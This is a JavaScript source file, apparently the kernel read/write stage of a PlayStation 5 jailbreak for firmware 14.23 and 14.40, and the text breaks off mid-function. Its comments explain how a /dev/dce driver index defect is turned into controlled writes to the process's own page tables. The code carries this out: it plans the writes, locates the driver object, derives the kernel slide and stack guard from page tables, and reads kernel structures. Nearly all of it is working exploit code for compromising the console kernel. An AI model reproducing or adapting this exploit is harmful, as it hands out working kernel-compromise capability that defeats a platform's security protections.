/* Kernel read/write stage for PS5 14.23 and 14.40, on the probe core.
 *
 * What the console's earlier logged runs and the 14.22 code established about the
 * /dev/dce index-width defect:
 *  - ioctl 0x80308217 op 0x38 accepts only the low index values 0..3 (higher
 *    ones return 0x16 without writing), so one driver object gives four
 *    writes; with the high half of the index chosen for it, write j lands at
 *    selfMap + x, x = (FT + 0x388 + j*0x20a68) mod 32 GiB, which is one of
 *    this process's own page-table pages, and puts one fully controlled
 *    qword (a page-table entry) at +0xbc8 of that address; it also stores
 *    its own address at +0x10500 and the previous list head at +0x10510;
 *  - a second write with the same j is refused (0x10) because a flag the
 *    driver keeps at +0x20a54 of the address is set, and a destroyed and
 *    re-created object lands at the same address. Around the flag the driver
 *    writes [x+0x20a30] = FT, +0x20a3c = FT+0xcc688, +0x20a40 = FT+0xcc690,
 *    +0x20a44 = record[0xb], +0x20a48 = FT+0xcc68c, +0x20a4c = record[0xa],
 *    +0x20a50 = 0, +0x20a54 = 1. The kernel leaves a 16 KiB page alone when
 *    its first entry does not look present, and maps a page over such
 *    entries without looking at them, so a 16 KiB page mapped over the
 *    flag's four entries, touched and unmapped, clears the flag. That first
 *    entry is known not to look present for ranges 0 and 1 only (the low
 *    half of range 0's is zeroed the same way before the first write), so
 *    only those two ranges are reused. The driver puts the node of a write on
 *    a list of the object, which its other threads walk as well (a change of
 *    the display layout, the resume of a pending object); the node is an
 *    address of this process's self-map slot, a fault in any other thread.
 *    So the node is taken off the list as soon as the write has returned:
 *    the object destroyed and a fresh one made (until the kernel's memory
 *    can be written), the list's head put back by hand after. The entry the
 *    write planted stays where it is either way;
 *  - the first 1.5 GiB of physical addresses can be read through the
 *    controlled entry (768 pages, console-measured); the read at 0x60000000 killed the
 *    console. Everything this stage reads lies below 0x5c000000.
 *
 * So the stage
 *  1. finds the object (hinted, or by mapping it, destroying it and mapping
 *     it again: the pages that appear and disappear are exactly its own; the
 *     coarse passes cover first the band of the kernel map in which every
 *     boot of the Pro logged so far placed it, then the range above 2 GiB
 *     in which every boot of the other model placed it, the whole range
 *     only when both fail);
 *  2. maps every table page its four writes can reach as a whole 2 MiB region
 *     (no gaps between them in which other allocations could land on
 *     damaged table entries), with one touched page at the start;
 *  3. maps physical pages, one per write (a new object every second write),
 *     looking for one of the flooded table pages. Before every read the
 *     translation cache is emptied by touching 4096 other pages, because
 *     the entry behind the read address changes with every write and
 *     nothing tells the processor;
 *  4. with one more write maps the found table page writable. From then on
 *     the process writes its own page-table entries: it searches the memory
 *     around it for this process's top-level table (the page whose self-map
 *     entry names the page itself and whose entries lead down to the found
 *     page), maps it writable too, and translates kernel
 *     addresses through the kernel's tables;
 *  5. reads the process id and the handle out of the driver object through
 *     the kernel's tables and again through an entry of its own, then writes
 *     one word into an unused field of the object, reads it back both ways
 *     and restores it (kernel text is not read: it may be execute-only under
 *     the hypervisor);
 *  6. repairs what the driver writes broke (every reserved page whose table
 *     entries were overwritten is mapped again by the kernel and the extra
 *     bookkeeping entry that this adds is removed again by hand; every other
 *     leftover byte in our table pages is zeroed) and closes everything.
 * Inert until run() is called.
 *
 * Leak-free mode ("pt mode", the 14.40 port of this stage): the run never
 * asks for the routing-socket leak (over-read of rt_msg2, patched in
 * 14.40). Slide, the map's start m1 and the guard are derived instead,
 * right here where the map would have been found, from the
 * page tables and the image's own bytes (ptDeriveCore, with the pure
 * helpers next to floodLike; the facts are in the PTDERIVE row):
 *  - the top-level slot's window 0xffffffff80000000..0x10000000000000000
 *    (the kernel's PDPT entries 510 and up: the slide can carry the image
 *    past the window's first gigabyte - run 0 of the logs has its link at
 *    0xffffffffd9d20000) is probed for its first mapped block (the same
 *    safe probes the object search uses); the run's 64 KiB blocks are then
 *    tried, lowest first, each proven by 64 rodata bytes the image carries
 *    exactly once, until one names the image's first byte. Its distance
 *    from LINK_BASE is the slide (checked: 64 KiB aligned, under 4 GiB);
 *  - the image's place in memory is the pool's start plus the slide's
 *    gigabyte remnant plus 0x210000 (four of four logged runs), and it is
 *    proven by 64 rodata bytes the image carries exactly once;
 *  - the guard global is read there; in pt mode its word IS the canary;
 *  - the kernel's pmap structure gives the kernel's top-level table twice
 *    (+0x20 through the map, +0x28 as cr3); the table is read and must
 *    name itself through the self-map slot;
 *  - in that table, the top half's present entry other than the self-map's
 *    whose table is the page right below the top-level page is the kernel's
 *    map of memory (so in four real tables; the slot differs per boot); the
 *    map's start is the two table addresses already read (the top-level
 *    table's place through the map less the table's own physical address);
 *  - link is then walked through the kernel's tables (511 -> 510 ->
 *    directory -> table) and must come out at the proven place.
 * A check that fails throws krw-pt-derive-<why> and the run closes as any
 * run does that stops before the helper page: nothing of the kernel has
 * been written, the reads were the driver's own, and closeTables puts the
 * top-level entries back. Nothing of the leak's way remains in this
 * release: the derivation is the only way the map's start and the
 * kernel's place are found.
 */
(function (root) {
    "use strict";

    var LINK_BASE_1422 = 0xffffffff80210000n;
    /* link addresses in the 14.22 image */
    var PML4_SLOT = 0xffffffff83d87e60n;      /* qword: physical address of the kernel's top-level table */
    var PTUSE_TABLE = 0xffffffff83d87e90n;    /* tables that count the mappings in each page-table page */
    var KMAP = 0xffffff8000000000n, RAM = 0x400000000n;
    var ENTRY_MASK = 0x000ffffffffff000n;
    var RO = 0x25n, RW = 0x67n, LARGE = 0x80n;      /* LARGE: a 1 GiB entry in a directory page */
    var MARKER = 0x303352574e52454bn;   /* the eight bytes "KERNWR30" */
    var DEFAULT_HINTS = [0xffffff806c000000n, 0xffffff8074728000n];
    /* the driver's node layout: node = FT + 0x388 + index * STRIDE */
    var STRIDE = 0x20a68n, MOD = 32n * 0x40000000n, COPY = 0x10518n;
    /* what the write touches outside the copy: a flag with fields around it,
     * and at +0x10500 the node's own address */
    var FIELD_LO = 0x20a30n, FIELD_HI = 0x20a58n, FLAG = 0x20a54n, PTE_OFF = 0xbc8n, SELF_OFF = 0x10500n;
    var RANGES = 4;                            /* the driver accepts low indexes 0..3 */
    var OBJECT_STEPS = 56;                     /* 0xdd330 bytes rounded to 16 KiB pages */
    var SEARCH_LO = 0x800000n, SEARCH_HI = 0x80000000n, SEARCH_GRID = 0x80000n;
    var HIGH_HI = 0x100000000n;                 /* the search for an object above 2 GiB ends here */
    var MAX_CYCLES = 12000;
    var EVICT_PAGES = 4096;                    /* pages touched to empty the translation cache */
    var INV = 1n;                              /* inverse of STRIDE / 8 modulo 2^29 */
    for (var t0 = 0; t0 < 30; t0 += 1)
        INV = (INV * (2n - 16717n * INV)) % (1n << 29n);

    /* Who a process is, and where the kernel keeps a few things that are
     * asked of it: offsets and link addresses of the 14.22 kernel, the same
     * ones the public payloads carry for 14.00–14.22. */
    var UCRED = Object.freeze({pid: 0xbc, cred: 0x40, fd: 0x48, dynlib: 0x3e8, size: 0xb0});
    var KSYM = Object.freeze({allproc: 0xffffffff837c9ea0n, rootvnode: 0xffffffff8404b510n,
        secflags: 0xffffffff81c94064n, kernelPmap: 0xffffffff83d88ff8n, pmapLock: 0xffffffff8157abcen});

    /* ---- the leak-free mode ("pt mode") ----
     * The facts the leak used to hand over are read out of the page tables
     * and the image's own bytes. The image sits in the top-level slot's
     * gigabyte window 0xffffffff80000000..0xffffffffc0000000 (entry 510 of
     * the kernel's PDPT); the kernel's map of memory lies under a top-level
     * slot the kernel picks per boot (its global at 0xffffffff83d89298,
     * the same address in the 14.22 and the 14.40 image). The
     * offsets here are byte offsets into the image (link addresses less
     * LINK_BASE), for the 14.22 image.
     *  PT_GUARD_OFF    the stack guard global (0xffffffff83b5c310)
     *  PT_PMAP_OFF     the kernel's pmap structure (0xffffffff83d88ff8),
     *                  +0x20 the table through the map, +0x28 as cr3
     *  PT_SIG_OFF/INPAGE  64 rodata bytes at 0xffffffff814dbf9e that the
 *                  image carries exactly once; they prove the
 *                  image's place in memory. The other offsets are the
 *                  image's data globals, which keep their addresses in the
 *                  14.40 image as well (checked against both images: guard
 *                  13370 and
 *                  kernelPmap 108 lea references at the same addresses);
 *                  only the signature moves in 14.40 (0xffffffff814dc70c,
 *                  offset 0x12cc70c). */
    /* Offset fix: the literals that stood here (0x1943b310 /
     * 0x3b77ff8 / 0x3b78298) were not the image offsets of the VAs the
     * comments name; pt mode could never pass krw-pt-derive-guard-unread.
     * Written as VA - LINK_BASE so they cannot drift again. True offsets
     * 0x394c310 / 0x3b78ff8 / 0x3b79298, verified against both kernel
     * files (rip-relative refs at the same VAs 14.23 and 14.40:
     * guard 13366/13371, kernelPmap 108/108, dmap slot 264/264). */
    var PT_GUARD_OFF = 0xffffffff83b5c310n - LINK_BASE_1422;    /* 0x394c310 */
    var PT_PMAP_OFF = 0xffffffff83d88ff8n - LINK_BASE_1422;     /* 0x3b78ff8 */
    var PT_SIG_OFF = 0x12cbf9en, PT_SIG_INPAGE = 0xf9e;
    /* the same 64 bytes sit 0x76e further in 14.40 (binary-verified: image
     * offsets 0x12cbf9e and 0x12cc70c).  The
     * place inside the page is a plain number: it is added to an index */
    var PT_SIG_BY_FW = {"14.23": [0x12cbf9en, 0xf9e], "14.40": [0x12cc70cn, 0x70c]};
    var PT_SIG_HEX = "4672656542534420454c46363400676574496e446972656374426c6f636b333200" +
        "6b68656c705f6e65775f68686f6f6b5f72656769737465726564005e080073";
    /* the image window: the top-level slot 511 covers 0xffffffff80000000
     * up to the end of the address space; the kernel's PDPT entries 510
     * and 511 (and 512 and up, past the slot's second gigabyte) take the
     * image as the slide moves it - run 0 of the logs has its link at
     * 0xffffffffd9d20000, already the second gigabyte of the slot. The
     * probes stop at the first mapped block, so the whole slot is scanned
     * from below; the exclusive bound is 2^64 (bigint, never reached). */
    var PT_WIN_LO = 0xffffffff80000000n, PT_WIN_HI = 0x10000000000000000n;
    var PT_FINE = 0x10000n;                          /* the 64 KiB block of the fast search */
    var PT_GIB = 0x40000000n, PT_POOL2 = 0x880000000n;
    var PT_NX = 0x8000000000000000n;
    var PT_SIG = (function (h) {
        var out = new Uint8Array(h.length / 2), i7;
        for (i7 = 0; i7 < out.length; i7 += 1) out[i7] = parseInt(h.substr(i7 * 2, 2), 16);
        return out;
    })(PT_SIG_HEX);

    /* The kernel's security block, where the debug settings live: read and
     * reported, never written. On this firmware a processor write into it
     * (through any mapping) crashes the console (seen on the console,
     * 2026-11-24); the public payloads write it by DMA on 7.00 and later.
     * The block is recognised by the list of processes lying where the
     * kernel of 14.22 keeps it and by a retail target id in the block. */
    async function debugSettings(kread, kwrite, kread64, kwrite64, kwrite32, slide, kread2, krd64) {
        var out = {ok: 0, written: 0}, plaus = true, first, pid, s, b;
        first = await krd64(KSYM.allproc + slide);
        out.allprocFirstHex = hex64(first);
        if (!(first > 0xffff800000000000n && first < 0xffffffff80000000n)) plaus = false;
        if (plaus) {
            pid = u32(await kread2(first + BigInt(UCRED.pid), 4), 0);
            out.firstPid = pid;
            if (pid >= 0x100000) plaus = false;
        }
        s = KSYM.secflags + slide;
        b = await kread2(s, 0x90);
        out.before = Object.freeze({security: u32(b, 0), target: b[9], qa: u32(b, 0x24), utoken: b[0x8c]});
        out.sane = plaus && b[9] >= 0x80 && b[9] <= 0x9f ? 1 : 0;
        out.error = plaus ? (out.sane ? "not-written-here" : "security-block-not-recognised") :
            "process-list-not-recognised";
        return Object.freeze(out);
    }

    function hex64(n) {
        return "0x" + BigInt.asUintN(64, typeof n === "bigint" ? n : BigInt(n)).toString(16);
    }
    function hexLE(value) {
        var s = BigInt.asUintN(64, value).toString(16), out = "", i;
        while (s.length < 16) s = "0" + s;
        for (i = 14; i >= 0; i -= 2) out += s.slice(i, i + 2);
        return out;
    }
    function u64(data, off) {
        var v = 0n;
        for (var i = 7; i >= 0; i -= 1) v = (v << 8n) | BigInt(data[off + i]);
        return v;
    }
    function u32(data, off) {
        return (data[off] | (data[off + 1] << 8) | (data[off + 2] << 16) |
            (data[off + 3] << 24)) >>> 0;
    }
    function leBytes(v) {
        var out = [], u = BigInt.asUintN(64, v);
        for (var i = 0n; i < 8n; i += 1n) out.push(Number(u >> (i * 8n) & 0xffn));
        return out;
    }
    function le32(v) {
        var u = BigInt.asUintN(32, v);
        return [Number(u & 0xffn), Number(u >> 8n & 0xffn), Number(u >> 16n & 0xffn),
            Number(u >> 24n & 0xffn)];
    }
    function imageStart(b) {
        var pro = [0x55, 0x48, 0x89, 0xe5, 0x53, 0x48, 0x83, 0xec, 0x18], i;
        if (!b || b.length < 25 || b[0] !== 0xe8) return 0;
        for (i = 6; i < 16; i += 1) if (b[i] !== 0) return 0;
        for (i = 0; i < pro.length; i += 1) if (b[16 + i] !== pro[i]) return 0;
        return 1;
    }
    function slotBase(slot) {
        return 0xffff000000000000n | (BigInt(slot) << 39n);
    }
    function byValue(a, b) {
        return a < b ? -1 : a > b ? 1 : 0;
    }
    /* Ranges of the self-map slot (bytes from the slot's base) that one
     * write with target x can change. */
    function writeRanges(x) {
        return [[x, x + COPY], [x + FIELD_LO, x + FIELD_HI]];
    }
    /* The page-table pages (as their base in the self-map slot) whose entries
     * one write can change. */
    function pagesOf(x) {
        var out = [], ranges = writeRanges(x), r, a, i, seen;
        for (r = 0; r < ranges.length; r += 1)
            for (a = ranges[r][0] & ~0xfffn; a < ranges[r][1]; a += 0x1000n) {
                seen = false;
                for (i = 0; i < out.length; i += 1) if (out[i] === a) seen = true;
                if (!seen) out.push(a);
            }
        out.sort(byValue);
        return out;
    }
    /* The table pages of write x whose first four entries (the page this
     * stage keeps mapped at the start of every table page) are overwritten. */
    function clobberedPages(x, pages) {
        var out = [], ranges = writeRanges(x), i, k, hit;
        for (i = 0; i < pages.length; i += 1) {
            hit = false;
            for (k = 0; k < ranges.length && !hit; k += 1)
                if (ranges[k][0] < pages[i] + 0x20n && ranges[k][1] > pages[i]) hit = true;
            if (hit) out.push(pages[i]);
        }
        return out;
    }
    /* Where the defect's write lands for low index j. The target must be one
     * of this process's page-table pages: the self-map address
     * slotBase + x with x = (FT + 0x388 + j*STRIDE) mod 32 GiB. The user
     * address whose table page that is, is x << 9: below 16 GiB of x it lies
     * below 8 TiB, where the process can map (from HIGH_LIMIT on only with
     * the flag MAP_HIGH, see run). */
    function plan(object, j, selfSlot) {
        var cj = 0x388n + BigInt(j) * STRIDE;
        var x = (object + cj) % MOD;
        if (x >= 0x400000000n) return null;
        var sb = slotBase(selfSlot);
        var m = (sb + x - object - cj) / MOD;
        if (m * MOD + object + cj !== sb + x) return null;
        var k = BigInt.asUintN(29, BigInt.asUintN(29, m) * INV);
        var index = BigInt(j) + (k << 32n);
        if (BigInt.asUintN(64, index * STRIDE) !== BigInt.asUintN(64, sb + x - object - 0x388n))
            return null;
        var pages = pagesOf(x);
        /* the controlled qword must not land in the page's own four entries */
        if ((((x + PTE_OFF) & 0xfffn) >> 3n) < 4n) return null;
        return Object.freeze({j: j, x: x, target: sb + x, index: index,
            ptePage: (x + PTE_OFF) & ~0xfffn, pteSlot: ((x + PTE_OFF) & 0xfffn) >> 3n,
            pages: Object.freeze(pages)});
    }
    /* user address of the page whose table entry is the write's controlled qword */
    function pteAddress(p) {
        return (p.ptePage << 9n) + (p.pteSlot << 12n);
    }
    /* The 16 KiB page (four table entries) that holds the flag of write p:
     * its user address. */
    function flagAddress(p) {
        var g = ((p.x + FLAG) & 0xfffn) >> 3n & ~3n;
        return ((p.x + FLAG) & ~0xfffn) * 0x200n + (g << 12n);
    }
    /* true when every byte of b is zero */
    function allZero(b) {
        for (var i = 0; i < b.length; i += 1) if (b[i] !== 0) return false;
        return true;
    }
    /* Is this the table page of a flooded region: nothing present between
     * entries lo and hi except the three 16 KiB pages, each mapped by four
     * entries with the present, writable and user bits? `base` is the entry
     * the buffer starts with. Returns how many of the three pages lie
     * completely inside [lo, hi). */
    function floodLike(buf, lo, hi, groups, base) {
        var want = {}, g, k, e, v, found = 0;
        base = base || 0;
        for (g = 0; g < groups.length; g += 1)
            for (k = 0; k < 4; k += 1) want[groups[g] * 4 + k] = 1;
        for (e = lo; e < hi; e += 1) {
            v = u64(buf, (e - base) * 8);
            if (want[e]) {
                if ((v & 7n) !== 7n || (v & ENTRY_MASK) >= RAM) return 0;
                if ((e & 3) === 3) found += 1;
            } else if (v & 1n) return 0;
        }
        return found;
    }

    /* ---- the pt mode's pure page-table helpers (tested offline) ---- */
    /* a kernel pointer of the map of memory (the same shape the stage's
     * searches ask of the leak's pointers) */
    function ptKshape(v) { return v >= 0xffff800000000000n && v < 0xffffffff80000000n; }
    /* entry idx of a table page */
    function ptEntry(page, idx) { return u64(page, idx * 8); }
    function ptPresent(e) { return (e & 1n) === 1n; }
    function ptLarge(e) { return (e & 0x80n) === 0x80n; }
    /* a top-level table names itself: the entry of the self-map slot is
     * present, maps whole pages (not a large one), and names the page */
    function ptSelfNamed(page, sd, pa) {
        var e = ptEntry(page, sd);
        return ptPresent(e) && !ptLarge(e) && (e & ENTRY_MASK) === pa ? 1 : 0;
    }
    /* the map's gigabyte that carries physical 0: the present 1 GiB entry
     * whose physical address is zero. Returns its index, or -1. */
    function ptDmapZero(page) {
        var k, e;
        for (k = 0; k < 512; k += 1) {
            e = ptEntry(page, k);
            if (ptPresent(e) && ptLarge(e) && (e & ENTRY_MASK) === 0n) return k;
        }
        return -1;
    }
    /* the top-level slot of the kernel's map of memory: the entry of the
     * top-level slot the map's start names (its bits 39 to 47), other than
     * the self-map's: present, not large, its table below the top-level page
     * itself. (The slot differs per boot. In the Pro's tables - 47 dumps -
     * the table is the page right below the top-level page, cr3 - 0x1000; in
     * a fat's - 11 dumps, 29 November 2026 - it lies 0x14000 below it, so
     * the distance is not asked for.) Returns -1 when the entry is not the
     * map's. */
    function ptDmSlot(page, sd, cr3, m1) {
        var i = Number((m1 >> 39n) & 0x1ffn), e;
        if (i < 256 || i === sd) return -1;
        e = ptEntry(page, i);
        return ptPresent(e) && !ptLarge(e) && (e & ENTRY_MASK) < cr3 ? i : -1;
    }
    function ptSigAt(page, off) {
        var i7;
        if (page === null || off + PT_SIG.length > page.length) return 0;
        for (i7 = 0; i7 < PT_SIG.length; i7 += 1)
            if (page[off + i7] !== PT_SIG[i7]) return 0;
        return 1;
    }
    /* what the probes may call the image's first block: at or above the
     * link base, 64 KiB aligned, less than 4 GiB above it (the image must
     * stay inside its gigabyte window, which ends 0x3fdf0000 above) */
    function ptSlideOk(link) {
        var slide;
        if (link < LINK_BASE_1422) return 0;
        slide = link - LINK_BASE_1422;
        return (link & 0xffffn) === 0n && slide < 4n * PT_GIB ? 1 : 0;
    }
    /* where the image may lie in memory for a virtual link: the console
     * put it at the pool's start plus the link's gigabyte remnant - the
     * same fact the leak path's guess uses (kernphys = pool + slide's
     * remnant + 0x210000, and 0x210000 is LINK_BASE's own remnant), in
     * four of four logged runs. The first pool is tried for the consoles
     * whose kernel keeps nothing in the second one. */
    function ptKernphysCands(link) {
        var rem = link & (PT_GIB - 1n);
        return [PT_POOL2 + rem, rem];
    }
    /* which pool the kernel's image is looked for in when there is no leak
     * (pt mode, 5 December 2026): the driver object's place in the kernel's
     * map, the fact the stage already knows the other model by (its ports,
     * its guessed steps). In every run logged so far (2026-11-29 to
     * 2026-12-05) a console whose object lies 2 GiB or more above the map's
     * start keeps nothing in the second pool - a fat: 0xffffff80a2190000 to
     * 0xffffff80aeef8000 - and one whose object lies below it has the pool -
     * a Pro: 0xffffff8066e30000 to 0xffffff8075218000. It must be known
     * before ptDeriveCore: its first kernel read is the image candidate of
     * the pool, and on the fat that read in the second pool killed the
     * kernel. (The top-level table's own entry was tried first and is not
     * the way: the kernel will not copy from that page, write-14.) */
    function ptPoolOfObject(objectHigh) {
        return Object.freeze({noSecondPool: objectHigh ? true : false,
            poolWhy: objectHigh ? "object-above-2gib-no-second-pool" : "object-below-2gib-second-pool"});
    }
    /* where the scan for the image starts: above the window's first 2 MiB
     * page.  On the console (2026-12-04, slide 0xe740000) that page answers
     * mapped while the image lies 0xe740000 higher: it is not the image
     * (the kernel's mapping of low memory), and no image can start below
     * the link base anyway */
    var PT_SCAN_LO = 0xffffffff80200000n;
    /* the image's segments are 62 MiB; a mapped run much shorter than that
     * is not the image, and no read is spent on it.  The same 32 MiB is
     * the fast search's coarse step (PT_STEP below). */
    var PT_IMAGE_MIN = 0x2000000n;
    var PT_STEP = PT_IMAGE_MIN;
    /* the mapped runs the last derivation saw (kept for its row when it
     * stops before the image is found) */
    var ptLayoutSeen = [];

    /* ---- the fast search (2026-12-05) ----
     * The console's cost lives in the probes (~17-30 ms each; a planted
     * read is ~15 ms).  The search this replaces stepped 2 MiB to the
     * image's region (207 probes on boot C), then walked 64 KiB down from
     * the hit (up to 31 more) and walked the run's end in 2 MiB steps
     * (~70 more).  This one keeps every check that follows and only finds
     * the run faster:
     *  1. coarse: 32 MiB steps from PT_SCAN_LO.  A run that holds the
     *     image is at least the image's 62 MiB long, and a mapped stretch
     *     that long cannot sit between two neighbouring grid points: the
     *     points cut the window into 32 MiB cells and an interval longer
     *     than a cell always covers one of them, so the image's run is
     *     hit.  At most 128 probes span the whole 4 GiB window; 14 on
     *     boot C (was 207 at 2 MiB).
     *  2. edge: the run's lowest 64 KiB block comes out of a binary
     *     search between the unmapped grid point under the hit and the
     *     hit itself, keeping [known unmapped, known mapped) and probing
     *     the midpoint until the two are neighbouring blocks - 9 probes
     *     for the 32 MiB span (log2(32 MiB / 64 KiB)).  Nothing is
     *     assumed about the run's alignment (the console's runs begin on
     *     2 MiB pages, but the search must not lean on that).  When the
     *     very first grid point, PT_SCAN_LO, answers mapped, there is no
     *     probed point under it and the run is taken to begin at
     *     PT_SCAN_LO's own block: the run may reach below the scan's
     *     start, but nothing is missed - no image can lie under
     *     PT_SCAN_LO (the link base sits one 64 KiB block above it and
     *     ptSlideOk refuses every block under the link base).
     *  3. length: ONE probe at start + 32 MiB decides - mapped: the run
     *     is long enough to hold the image; unmapped: short.  The old
     *     ptRunEnd measured the run's true end first (~70 probes).  The
     *     row's `runs` reports [start, start + 32 MiB] for every run: for
     *     a long run a PREFIX (the end point answered mapped, the run
     *     goes on behind it, its true end is not measured), for a short
     *     run the first unmapped coarse point (the run ends somewhere
     *     under it).  A short run costs no read and the scan resumes two
     *     steps up; a long run whose 512 blocks gave no signature is
     *     stepped past at 32 MiB steps to the first unmapped point (4-5
     *     probes for the console's ~139 MiB kernel run; the old walk cost
     *     ~70 at 2 MiB), so the mappings behind it are not taken for runs
     *     of their own.
     *  Waste gone from the old pattern: the known-unmapped run end that
     *  ptFindLink re-probed as every round's first step, the walk-down
     *  and the end walk, and (free of risk, imageAt already asked such
     *  blocks nothing) the image scan never runs below the link base
     *  except from PT_SCAN_LO's own block, where ptSlideOk still refuses
     *  every block under the link base before any read. */
    /* the first mapped point of the 32 MiB grid at or above `from`, with
     * the point under it: {hit, under}.  `under` is probed unmapped - the
     * binary search's lower edge; `under0` carries the previous round's
     * unmapped point and comes back null only when the very first probe
     * of the whole search answered mapped. */
    async function ptCoarseHit(probe, from, under0) {
        var va, hit = -1n, under = under0;
        for (va = from; va < PT_WIN_HI && hit < 0n; va += PT_STEP)
            if (await probe(va)) hit = va; else under = va;
        return {hit: hit, under: under};
    }
    /* the lowest mapped 64 KiB block of the run: `under` probed unmapped,
     * `hit` probed mapped; the midpoint is probed and the invariant
     * [known unmapped, known mapped) kept until the two are neighbouring
     * blocks - 9 probes over the 32 MiB span, whatever the alignment */
    async function ptLowBlock(probe, under, hit) {
        var mid;
        while (hit - under > PT_FINE) {
            mid = under + ((hit - under) >> 1n);
            if (await probe(mid)) hit = mid; else under = mid;
        }
        return hit;
    }
    /* the first unmapped coarse point at or above `va`: the way past a
     * long run that gave no signature (its check point is known mapped,
     * so the caller starts the walk one step above it) */
    async function ptCoarseEdge(probe, va) {
        while (va < PT_WIN_HI && await probe(va)) va += PT_STEP;
        return va;
    }

    /* The pt-mode derivation, with the console primitives injected so that
     * the stage and the offline tests run this one code. env:
     *  probeMapped(va)  1 when the kernel address resolves (a oneProbe)
     *  readPage(pa)     the physical page's 4096 bytes, or null
     *  readObj(pa, n)   n bytes at the physical address pa, or null
     *  paReadable(pa)   whether the driver's mapping may read this pa
     *  sd               the self-map slot found for this process
     *  link             the link base to walk to (leak mode: the leak's)
     * Walks the facts out of the tables; throws krw-pt-derive-<why> when a
     * check fails. Only reads. */
    async function ptDeriveCore(env) {
        var lnk = -1n, phys = -1n, guard, kk, pm4, cr3, slot, kpb, dmi,
            m1, cand, cands, i8, pg, w, wpa, lev, ee, page, pool;
        var from, low, runs, layout = ptLayoutSeen = [],
            coarse, under = null, longRun;
        /* one 64 KiB block as the image's first: below the link base it never
         * is; else the rodata bytes must stand at the place the slide's
         * remnant names (ptKernphysCands: the second pool's start plus the
         * remnant, as the console showed, then the first pool for the
         * consoles whose kernel lies there).  Once a pool answered a
         * readable page, the next pool is not asked for this block (on the
         * Pro the image is in the second one: one read per block).  Sets
         * phys when it is. */
        async function imageAt(up) {
            var cands, cand, i8, pg;
            if (!ptSlideOk(up)) return false;
            cands = ptKernphysCands(up);
            for (i8 = 0; i8 < cands.length; i8 += 1) {
                cand = cands[i8];
                if (!env.paReadable(cand)) continue;
                pg = await env.readPage(cand + PT_SIG_OFF);
                if (ptSigAt(pg, PT_SIG_INPAGE)) { phys = cand; return true; }
                if (pg !== null) break;
            }
            return false;
        }
        /* the image inside a mapped run [low, end), block by block from the
         * run's start.  The run's lowest block is at most one 2 MiB page
         * under the first coarse hit, and the image's first byte is under
         * that hit: on the console (two boots) the image began 0 to 17
         * blocks above the run's start.  512 blocks (32 MiB) are looked at
         * at most.  Returns the block that proved the image, else -1. */
        async function imageIn(low, end) {
            var up;
            for (up = low; up < end && up < low + 512n * PT_FINE; up += PT_FINE)
                if (await imageAt(up)) return up;
            return -1n;
        }
        if (env.link !== null && env.link !== undefined) {
            /* cross-check: the slide is the leak's, the rest is derived */
            if (!ptSlideOk(env.link)) throw new Error("krw-pt-derive-slide-range-" + hex64(env.link));
            for (from = env.link; lnk < 0n && from < env.link + 64n * PT_FINE; from += PT_FINE)
                if (await imageAt(from)) lnk = from;
        } else {
            /* the first mapped run in which a block proves the signature
             * is the image; a run that is not (the window's first 2 MiB
             * page maps low memory on the console, and other runs may lie
             * in between or run into the image) is left behind and the
             * search goes on above it.  layout keeps what the window
             * looked like, for the row - [start, start + 32 MiB] per run:
             * for a long run a mapped prefix (the run goes on behind it),
             * for a short one the first unmapped coarse point (the run
             * ends under it); see the fast search's comment above */
            for (from = PT_SCAN_LO, runs = 0; lnk < 0n && runs < 64; runs += 1) {
                coarse = await ptCoarseHit(env.probeMapped, from, under);
                if (coarse.hit < 0n) break;
                under = coarse.under;
                /* the run's lowest 64 KiB block, 9 binary probes down from
                 * the coarse hit; PT_SCAN_LO's own block when the search's
                 * very first probe answered mapped (no probed point under
                 * it - see the fast search's comment) */
                low = under === null ? PT_SCAN_LO :
                    await ptLowBlock(env.probeMapped, under, coarse.hit);
                /* long enough to hold the image? one probe, 32 MiB up */
                longRun = await env.probeMapped(low + PT_STEP);
                if (layout.length < 16) layout.push([low, low + PT_STEP]);
                if (longRun) {
                    lnk = await imageIn(low, low + PT_STEP);
                    if (lnk < 0n) {
                        /* long, but not the image: past it, to the first
                         * unmapped coarse point, so the mappings behind it
                         * are not taken for runs of their own */
                        from = await ptCoarseEdge(env.probeMapped,
                            low + PT_STEP + PT_STEP);
                        under = from;
                        from += PT_STEP;
                    }
                } else {
                    /* short: left behind without a read; the unmapped
                     * check point is the next round's known-unmapped edge */
                    from = low + PT_STEP + PT_STEP;
                    under = low + PT_STEP;
                }
            }
        }
        if (lnk < 0n) throw new Error("krw-pt-derive-image-not-found");
        if (!ptSlideOk(lnk)) throw new Error("krw-pt-derive-slide-range-" + hex64(lnk));
        pg = await env.readObj(phys + PT_GUARD_OFF, 8);
        if (pg === null) throw new Error("krw-pt-derive-guard-unread");
        guard = u64(pg, 0);
        if (guard === 0n) throw new Error("krw-pt-derive-guard-zero");
        kk = await env.readObj(phys + PT_PMAP_OFF + 0x20n, 0x10);
        if (kk === null) throw new Error("krw-pt-derive-structure-unread");
        pm4 = u64(kk, 0);
        cr3 = u64(kk, 8) & ~0xfffn;
        if (!ptKshape(pm4) || cr3 < 0x1000n || cr3 >= 0x1000000000n)
            throw new Error("krw-pt-derive-table-addresses-" + hex64(pm4) + "-" + hex64(cr3));
        kpb = await env.readPage(cr3);
        if (kpb === null) throw new Error("krw-pt-derive-table-unread");
        if (!ptSelfNamed(kpb, env.sd, cr3)) throw new Error("krw-pt-derive-table-not-self-named");
        /* the map's slot comes out of the table itself; the image global
         * that was read for it first named no valid entry on the console
         * (2026-12-05) */
        m1 = BigInt.asUintN(64, pm4 - cr3);
        slot = ptDmSlot(kpb, env.sd, cr3, m1);
        if (slot < 0) throw new Error("krw-pt-derive-dm-slot-not-found");
        /* the map's start is the two addresses already read: the top-level
         * table's place through the map less its physical address (the
         * relation the leak path checks its measured start against).  The
         * table's second level was expected to hold a 1 GiB entry for
         * physical 0 and does not on the console (2026-12-05), so nothing
         * is read there; the slot the start names must be the table's. */
        dmi = Number((m1 >> 30n) & 0x1ffn);
        /* a whole number of gigabytes (so in the four logged tables), and
         * the slot the start names is the table's entry.  A refusal says
         * the start and the slot, for the row */
        if (!ptKshape(m1) || (m1 & (PT_GIB - 1n)) !== 0n ||
                Number((m1 >> 39n) & 0x1ffn) !== slot || !env.paReadable(cr3))
            throw new Error("krw-pt-derive-map-disagrees-" + hex64(m1) + "-" + slot);
        /* link walked through the kernel's tables: it must come out at the
         * proven place, which is also the present kernel-image mapping */
        w = cr3;
        wpa = -1n;
        for (lev = 0; lev < 4; lev += 1) {
            page = await env.readPage(w);
            if (page === null) throw new Error("krw-pt-derive-walk-unread-" + lev + "-" + hex64(w));
